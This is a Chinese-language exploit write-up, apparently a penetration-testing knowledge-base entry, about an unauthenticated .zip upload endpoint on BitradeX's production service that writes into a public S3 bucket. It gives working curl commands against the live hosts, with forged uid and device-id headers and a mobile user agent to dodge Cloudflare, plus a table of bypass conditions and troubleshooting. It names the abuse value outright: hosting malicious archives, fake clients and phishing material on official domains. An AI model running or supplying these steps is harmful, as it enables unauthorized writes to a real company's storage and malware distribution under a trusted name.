# BitradeX /v1/app/public/user/rpt/upload：零认证任意 .zip 写入公开桶

## 0. 一句话

`POST https://app.bitradex.ai/v1/app/public/user/rpt/upload` 落在 `public` 前缀，
**不做任何身份校验**：不要 Authorization / Cookie / 账号，只自造两个普通头
`uid`（任意数值，可填不存在账号）与 `device-id`（任意 UUID），即可上传任意字节；
服务端只检查「filename 后缀 `.zip`」+「分片 `Content-Type: application/zip`」，
把对象重命名成 `app/user/rpt/<YYYYMMDD_HHMMSS>_<8hex>.zip` 写进生产**公开桶**
`bitradex-prod-public`，匿名 ListBucket 可列、匿名 GET 可下、字节一致。
= 官方静态域（`static2.bitradex.co` / `static2.bitradex.mobi`）上的任意内容托管。

不是命令执行：后端是纯 S3 对象存储，不回源解压/解析，对象 MIME 固定 `application/zip`。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 凭据 | **无**。不带 `Authorization`/token/cookie |
| 头 | `uid: <任意数字串>`（如 70000000001，账号不存在也行）、`device-id: <UUID>` |
| UA | **移动端 UA**（iPhone/Safari）；桌面 UA 会被 Cloudflare 456 拦 |
| 表单 | 字段名必须 `file`；filename 必须 `.zip` 结尾；part 的 Content-Type 必须 `application/zip` |
| 网络 | 直连；执行机有本地代理时 `--noproxy '*'` / `trust_env=False` |

## 2. 复现（curl，全部实测）

```bash
# 1) 造一个带唯一标记的 zip（纯文本也能过，见第 3 步判据）
printf 'ARTEX_ZIPMARK_%s harmless' "$(date +%s)" > m.txt && zip -q probe.zip m.txt

# 2) 零认证上传
curl -sk --noproxy '*' \
  -A "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1" \
  -H "uid: 70000000001" \
  -H "device-id: 7AC38C1E-BFC8-486D-8FBE-5E2D5786FA9F" \
  -F "file=@probe.zip;filename=probe.zip;type=application/zip" \
  https://app.bitradex.ai/v1/app/public/user/rpt/upload
# → HTTP 200 {"code":0,"msg":"Success.","data":{},"ts":1793815345721}

# 3) 匿名确认落点（无任何凭据）
curl -sk --noproxy '*' "https://static2.bitradex.co/?list-type=2&prefix=app/user/rpt/&max-keys=20"
# → 200 <ListBucketResult><Name>bitradex-prod-public</Name>
#      <Key>app/user/rpt/20261113_151208_594dc809.zip</Key><Size>183</Size>

# 4) 匿名下载 + 字节比对（这才是「写原语成立」的判据）
curl -sk --noproxy '*' -o got.zip \
  "https://static2.bitradex.co/app/user/rpt/20261113_151208_594dc809.zip"
sha256sum got.zip probe.zip    # 两者必须一致
```

实测上传/回读样证：`183B zip`，`sha256=b43ac7e2a492c4b0fe1e6f90e7afebb74d82ca7b7aae7084472023b13940930e`，
对象内标记 `ARTEX_I14284_UNAUTH_f1f5a51ad8` 原样保留。

## 3. 判据（含阳性/阴性对照，排除「接口对谁都回 Success」）

| 用例 | 结果 | 说明 |
|---|---|---|
| 无 Authorization + 假 uid 上传真 zip | `200 {"code":0,"msg":"Success.","data":{}}` | 未授权成立 |
| `GET /v1/app/public/user/rpt/check`（同头） | `200 {"code":0,"data":false}` | public 面整体不看身份 |
| 不带 `uid` | `{"code":1,"msg":"用户报告上传异常 uid和device为空"}` | 证明 uid 只在业务层做非空判断 |
| 带 uid、不带 `device-id` | `{"code":1,"msg":"设备ID长度异常"}` | 同上 |
| `probe.zip` + 纯文本正文 + `application/zip` | `code:0` 成功 | **不校验 ZIP 魔数/内容** |
| `probe.zip` + `application/octet-stream` | `{"code":1,"msg":"文件类型不合法"}` | 只信 part Content-Type |
| 真 zip 改名 `probe.txt` / `text/plain` | `{"code":1,"msg":"只支持ZIP格式文件"}` | 只信后缀 |
| 10MB zip | `code:0`，桶内 `Size=10485880` | 未见大小/频次限制 |
| 匿名列桶 `prefix=app/user/rpt/` | 200 `<Name>bitradex-prod-public</Name>` | 落公开桶 |
| 匿名 GET 新键 | 200 `application/zip`，sha256 一致 | 任意内容公网可读 |

## 4. 边界与已证否（别浪费时间升级）

- 对象键完全由服务端生成（时间戳 + 8 位 hex），`filename` 里的 `../` 被 Cloudflare 403，
  即使进到后端落地路径也不变 → **不能写任意路径**。
- `uid` 含 `/../;` 等畸形 → `code:502`。
- 正文为 `text/html` / `svg` / `plain` → 「文件类型不合法」；把 part 改成非 zip 也被拒。
- 回读时 `?response-content-type=text/html&response-content-disposition=inline` → **HTTP 400**，
  对象 MIME 固定 `application/zip` → **不能做同源 HTML/存储型 XSS 钓鱼页**。
- 后端为 S3 对象存储，无解压、无解释器 → **不能升级为 WebShell / 服务器权限**。
- 结论：价值在「官方可信域名 + 可预测短路径 + 公网匿名可读」的任意内容托管
  （恶意压缩包/伪造客户端/钓鱼素材分发），以及污染 `app/user/rpt/` 用户日志命名空间。

## 5. 同任务关联条目

- KB `bitradex-prod-public-anon-listbucket-user-upload-prefix-enum`（id 645）：
  同桶匿名 ListBucket 与 `1/user/pub/` 枚举；本条提供的是**写入面**。
- KB `bitradex-app-upload-extension-only-no-content-validation-pub`（id 627）：
  另两条上传接口 `/v1/user/fa/item/upload`、`/v1/user/private/upload`，**需要普通用户 Bearer token**，
  且扩展名白名单只有 png/jpg/jpeg/gif/bmp；本条 `rpt/upload` 是**零认证 + .zip**。
- 桶的自定义回读域以 ListBucketResult 的 `Name` 与返回 Key 为准；本桶已知别名
  `static2.bitradex.co`、`static2.bitradex.mobi`、`bitradex-prod-public.s3.amazonaws.com`
  （原始抓包里回读主机字段被脱敏/拼接成异常串，实际以响应返回的域名为准）。

## 6. 常见失败原因

| 现象 | 原因 |
|---|---|
| HTTP 456 / Cloudflare 拦截页 | 用了桌面 UA |
| `code:1 用户报告上传异常 uid和device为空` | 漏 `uid` 头 |
| `code:1 设备ID长度异常` | 漏 `device-id` 头 |
| `code:1 只支持ZIP格式文件` | filename 不是 `.zip` 结尾 |
| `code:1 文件类型不合法` | part Content-Type 不是 `application/zip` |
| 证书错 / 回包被改写 / 200 变 403 | 执行机代理污染，必须 `--noproxy '*'` / `trust_env=False` |
| 列不到新键 | 用了别的桶的域名；以 `<Name>bitradex-prod-public</Name>` 与返回键为准 |